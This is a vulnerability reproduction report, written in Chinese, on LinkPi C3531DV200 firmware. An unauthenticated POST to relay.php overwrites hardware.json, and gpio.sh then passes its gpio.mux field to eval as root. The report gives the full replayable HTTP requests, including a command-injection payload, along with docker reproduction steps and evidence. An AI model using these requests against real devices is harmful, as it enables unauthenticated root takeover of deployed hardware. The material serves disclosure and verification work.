# VULN-gpiosh-eval-hardware-cmd-injection —— LinkPi C3531DV200 20260930 `/link/shell/gpio.sh` 对 `hardware.json` 的 `gpio.mux` 做 `eval`（relay.php 未认证写配置 → 启动时 root 命令注入）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi C3531DV200（HiSilicon HI3531DV200，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`）
- 组件：`/link/shell/gpio.sh` + `/link/config/hardware.json`（relay `conf/saveConfigFile`）
- 根因：
  - `gpio.sh` 启动时对 `hardware.json` 的 `gpio.mux` 字段执行 `eval`（拼接 shell 片段），配置内容可从 Web 端写入。
  - 未认证 `relay.php conf/saveConfigFile` 可整文件覆盖 `/link/config/hardware.json`。
- 触发：未认证 `POST /link/relay.php` 写 `hardware.json`，`gpio.mux` 含 `; <cmd> ;`；随后 `gpio.sh`（真机由 init.sh 第 19 行在开机时启动）执行 `eval` → root。
- 可观察现象（实测）：
  - `/config/hardware.json` 未认证直读（对照组能读到原始配置）；写入后 `GET /config/hardware.json` 可见注入的 `gpio.mux`。
  - `GET /config/gpio_9c1b6acb.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`（122 帧，sha256 `3c55f2a0b2c4ead239d0104e03a06e6b669a1f580dc1b7d7194bc2de64c24d4c`）、`poc/VULN-gpiosh-eval-hardware-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 真机时序：`init.sh` 第 19 行每次启动执行 `/link/shell/gpio.sh &`（root）；`eval gpio.mux` 只在 gpio.sh 启动时执行一次（随后进入 `while true` 循环）。因此真机路径：未认证写 `hardware.json` → 重启 → 开机 gpio.sh eval → root RCE。未认证重启入口 `relay.php system/systemReboot` 可达，但容器无 CAP_SYS_BOOT，未实测重启。
- 本实验容器内：镜像只起 php-fpm/nginx；用容器内 watcher（docker exec）等待 `hardware.json` 的 `gpio.mux` 出现 `;`，随即执行 `. /etc/profile; sh /link/shell/gpio.sh`（即 init.sh 第 19 行那一步）。镜像未改。
- C3531DV200 的 `hardware.json` 默认 `gpio.type` 为 `sysfs`（`gpio.mux`=`himm 0x010FF0048 0x1000`，`gpio.index`=`201`）；`gpio.sh` 的 `sysfsGPIO()` 同样先对 `gpio.mux` 的值做 `eval`，再碰 `/sys/class/gpio`。容器内 `/sys` 只读、`/sys/class/gpio/export` 不存在，eval 之后的 sysfs 操作报错退出，但 eval 发生在其之前，注入已执行。
- 干净容器要求：gpio.sh 启动后常驻，一次容器只复现一次；本轮每次验证均用全新容器。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-c3531dv200-20260930.zip`（125,638,743 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3531DV200/rootfs/rootfs-c3531dv200-20260930.zip`，
  Last-Modified 2026-10-10 07:39:28 GMT）
  - zip sha256：`4f09bc678dfe2854eb88203683e063e550e9bdc9e30960c81f6abbce5c44c012`
  - zip 内：`rootfs.ext4`（337,222,208 字节，**Android sparse v1.0**，sha256 `e8987ed98700f16595201f18bc292dce6240d8cc743bd96bfea588f940718d47`）、
    `kernel`、`u-boot.bin`、`config`、`logo.bin/jpg`、`lcd.bin`、`oled_update.bin`、`update.bin/jpg`；
    `config` 的 bootargs 为 `root=/dev/mmcblk0p5 rootfstype=ext4`，`chip=hi3531dv200`。
  - 稀疏转原始：`tools/sparse2raw.py unz/rootfs.ext4 unz/rootfs.raw`（block=4096，256000 块 → 1,048,576,000 字节，
    ext4，UUID 57f8f4bc-abf4-655f-bf67-946fc0f9f25b，sha256 `b4430f8cabf3956bd38a56f6f740affb39d7300266c91ce49778346442ce0455`）。
  - 解包：在 `debian:bookworm-slim` 容器内 `debugfs -R "rdump / /out/rootfs" /unz/rootfs.raw`（debugfs 1.47.0，
    root 身份写入，保留 ext4 权限位）；共 4944 个文件。
  - Web 文件核对：`/link/webflex`（499 个文件）与 ENC1 / ENC1V2 20260930 逐字节一致；
    `/usr/nginx/conf`（24 个文件）逐字节一致；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`。
  - 与 ENC1 20260930 的关系：`/link/webflex` 与 `/usr/nginx/conf` 逐字节一致；`/link/shell` 除 `cron.sh`、
    `init/chip.sh`（芯片初始化）与 2 个 `.swp` 外一致；`/link/bin` 少 `Monitor`、多 `Scriptor` 与 `gdb`；
    BusyBox 为 **v1.30.1**（ENC1/ENC1V2 为 1.20.2，ENC1V3 为 1.31.1，AHD01 为 1.34.1）；
    PHP 8.0.28、nginx 1.22.1 + nginx-http-flv-module 1.2.4 与 ENC1 一致。
- **镜像**：`linkpi-c3531dv200:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样（aarch64，glibc 2.29，`/lib/ld-linux-aarch64.so.1`，`/lib64/libc-2.29.so`）；
    动态链接的厂商二进制（busybox、`/link/bin/*`）在本 linux/arm64 容器原生运行；静态的厂商 php-fpm 与 nginx
    在本机 Apple-silicon VM CPU 上原生执行会 SIGILL，改用 `qemu-aarch64-static` 运行（`/usr/nginx/sbin/nginx`
    是包装脚本，把调用转给 `nginx.bin` + qemu，以覆盖 php-fpm 触发的 `nginx -s reload`）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.30.1，
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 架构/工具链：aarch64（aarch64-himix200-linux-gcc），glibc 2.29；ENC1 为 ARM32 uClibc。
  2. 机型配置：`group.json` `type`=C3531DV200；`hardware.json` `fac`/`model`=C3531DV200、`chip`=HI3531DV200、
     `function.remote`=false、`function.button`=false；`hardware.json` 的 `gpio` 段为 `type=sysfs`、`name=gpio25_1`、
     `mux`=`himm 0x010FF0048 0x1000`、`index`=201（ENC1 为 `himm` 型）；`config.json` 64.9K（多路 SDI/HDMI 输入）。
  3. `/link/bin/Monitor` 不存在（`app.sh` 的 `mk_mon_monitor()` 排除 chip=HI3531DV200）→ `/RPC6` 无后端；
     JSON-RPC 空指针条目改用 `/RPC2`→`/link/bin/NetManager`（同一 `JsonRPCServer` 实现）。
  4. BusyBox v1.30.1（ENC1 为 1.20.2）→ `tar` 拒绝符号链接成员，影响 `uploadPatch.php` 的 tar 解包。
  5. 本轮 21 条 VULN 迁移结果见 `README.md` 表格。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 挂一个等待 `hardware.json` 的 `gpio.mux` 含 `;` 后执行 `gpio.sh` 的 watcher（等价于重启后 init.sh 第 19 行）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_c3531dv200_20260930 linkpi-c3531dv200:20260930
PORT=$(docker port linkpi_c3531dv200_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_c3531dv200_20260930 sh -c '. /etc/profile; i=0; while [ $i -lt 900 ]; do mux=$(jq -r ".gpio.mux // empty" /link/config/hardware.json 2>/dev/null); case "$mux" in *\;*) break;; esac; sleep 0.2; i=$((i+1)); done; . /etc/profile; sh /link/shell/gpio.sh > /tmp/gpio.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-gpiosh-eval-hardware-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-gpiosh-eval-hardware-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/gpio_9c1b6acb.txt` | 404 | 153 |
| 37 | `GET /config/hardware.json` | 200 | 1313 |
| 50 | `POST /link/relay.php` | 200 |  |
| 62 | `GET /config/hardware.json` | 200 | 1014 |
| 75 | `GET /config/gpio_9c1b6acb.txt` | 404 | 153 |
| 87 | `GET /config/gpio_9c1b6acb.txt` | 200 | 51 |
| 99 | `GET /config/gpio_src_f9f81003.txt` | 200 | 2850 |
| 115 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ddd0407d7a22f83fd0d59f93
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=f1e447bc15ab27e3e591627880f72563; path=/
Location: /login.php
```

### 第 2 步：读取：`GET /config/hardware.json`（未认证，配置原样）

```http
GET /config/hardware.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ddd0407d7a22f83fd0d59f93
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "fac":"C3531DV200",
    "model":"C3531DV200",
    "chip":"HI3531DV200",
    "interfaceV":[
        {"name":"SDI-1","type":"SDI"},
        {"name":"SDI-2","type":"SDI"},
        {"name":"SDI-3","type":"SDI"},
        {"name":"SDI-4","type":"SDI"},
        {"name":"HDMI-A","type":"HDMI"},
        {"name":"HDMI-B","…
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 把 `gpio.mux` 写成注入串（写 `/link/config/hardware.json`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 1258
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-ddd0407d7a22f83fd0d59f93
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "config/hardware.json", "data": "{\"fac\": \"C3531DV200\", \"model\": \"C3531DV200\", \"chip\": \"HI3531DV200\", \"interfaceV\": [{\"name\": \"SDI-1\", \"type\": \"SDI\"}, {\"name\": \"SDI-2\", \"type\": \"SDI\"}, {\"name\": \"SDI-3\", \"type\": \"SDI\"}, {\"name\": \"SDI-4\", \"type\": \"SDI\"}, {\"name\": \"HDMI-A\", \"type\": \"HDMI\"}, {\"name\": \"HDMI-B\", \"type\": \"HDMI\"}], \"capability\": {\"decode\": {\"channels\": 8}, \"encode\": {\"maxSize\": \"4K\", \"maxPixel\": 746496000, \"BFrame\": false}, \"maxInput\": \"4K30\", \"maxOutput\": \"4K60\", \"extraVo\": \"HDMI2\", \"eth1\": true}, \"function\": {\"record\": true, \"carousel\": true, \"overlay\": true, \"dhcp\": true, \"wifi\": false, \"videoOut\": true, \"line\": true, \"mix\": true, \"portCtrl\": true, \"ndi\": true, \"srt\": true, \"hls\": true, \"serialport\": true, \"button\": false, \"intercom\": true, \"remote\": false, \"rtspAuth\": true, \"netPic\": true}, \"other\": {\"help\": \"120.78.2.184\"}, \"gpio\": {\"type\": \"sysfs\", \"name\": \"gpio25_1\", \"mux\": \"id > /link/config/gpio_9c1b6acb.txt; cat /proc/net/tcp > /link/config/gpio_src_f9f81003.txt; #\", \"index\": \"201\"}, \"usb\": {\"lnk\": \"1-1.3|1-1.4\"}}"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

注：写完后由容器内 `sh /link/shell/gpio.sh`（PoC 用 docker exec 触发；等价于设备上改配置后 gpio.sh 被调用）执行 `eval`，把 `gpio.mux` 拼进 shell。

### 第 4 步：读回：`GET /config/gpio_<hex>.txt` → `uid=0(root)`

```http
GET /config/gpio_9c1b6acb.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ddd0407d7a22f83fd0d59f93
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 5 步：来源：`GET /config/gpio_src_<hex>.txt`

```http
GET /config/gpio_src_f9f81003.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ddd0407d7a22f83fd0d59f93
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  14: 150011AC:0050 0141A8C0:BDDB 01 00000000:00000000 00:00000000 00000000     0        0 453880170 2 000000003fe68448 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`：**122 帧**；sha256 `3c55f2a0b2c4ead239d0104e03a06e6b669a1f580dc1b7d7194bc2de64c24d4c`
- nonce：`RV-ddd0407d7a22f83fd0d59f93`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57588`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/gpio_9c1b6acb.txt -> 404 before trigger: HTTP 404` |
| PASS | `read: GET /config/hardware.json (unauthenticated) returns the config JSON: HTTP 200 keys=['fac', 'model', 'chip', 'interfaceV', 'capability', 'function', 'other', 'gpio']` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile writes /link/config/hardware.json: HTTP 200 body[:80]='{\n    "result": "OK"\n}'` |
| PASS | `persist: GET /config/hardware.json shows the injected gpio.mux: HTTP 200` |
| PASS | `verify: GET /config/gpio_9c1b6acb.txt -> uid=0(root) (gpio.sh eval of gpio.mux): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.21', 80, '192.168.65.1', 48603)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径。
- 真机 himm/sysfs 分支的实际硬件操作。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md`
